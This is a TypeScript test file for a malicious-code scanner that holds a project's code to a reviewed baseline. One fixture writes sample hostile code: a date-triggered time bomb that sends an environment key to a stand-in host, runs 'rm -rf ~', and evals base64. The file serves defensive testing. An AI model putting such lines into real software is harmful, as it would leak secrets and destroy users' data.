// ASVS V10.1.1, V10.2.3, V10.2.4, V10.2.6 (Level 3): every network call, program run, file write, run-time code, fixed
// calendar date, embedded blob and credential-like literal in the product's code is held to the reviewed baseline
// docs/security/code-scan.json (scripts/code-scan.ts). A new one of any kind fails here until the baseline is written
// again and reviewed with the change.
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { BASELINE, scanCode, scanDiff, type Scan } from "../scripts/code-scan.js";

describe("the malicious-code scan", () => {
  it("the product's code matches the reviewed baseline", () => {
    const base = (JSON.parse(readFileSync(BASELINE, "utf8")) as { files: Scan }).files;
    expect(scanDiff(base, scanCode())).toEqual([]);
  });

  it("names each new place of each kind: a network call, a time bomb, a program run, eval, an embedded blob, a hard-coded key", () => {
    const root = mkdtempSync(join(tmpdir(), "scan-"));
    for (const r of ["src", "cloud/src", "worker/src"]) mkdirSync(join(root, r), { recursive: true });
    writeFileSync(join(root, "src/ok.ts"), "export const a = 1;\n");
    const before = scanCode(root);
    writeFileSync(join(root, "src/evil.ts"), [
      'import { spawn } from "node:child_process";',
      'if (Date.now() > new Date("2027-01-01").getTime()) { await fetch("https://x.example/" + process.env.KEY); spawn("sh", ["-c", "rm -rf ~"]); }',
      'eval(atob("YWxlcnQoMSk="));',
      `const blob = "${"QUJD".repeat(120)}";`,
      'const password = "hunter2hunter2";',
    ].join("\n"));
    expect(scanDiff(before, scanCode(root))).toEqual([
      "src/evil.ts: network 0 -> 1", "src/evil.ts: process 0 -> 2", "src/evil.ts: dynamic-code 0 -> 1",
      "src/evil.ts: time-literal 0 -> 1", "src/evil.ts: opaque-blob 0 -> 1", "src/evil.ts: credential 0 -> 1",
    ]);
  });

  it("CODEOWNERS covers the baseline, so a change to it asks for the owner's review", () => {
    expect(readFileSync(".github/CODEOWNERS", "utf8")).toMatch(/^\/docs\/security\/code-scan\.json\s+@/m);
  });
});
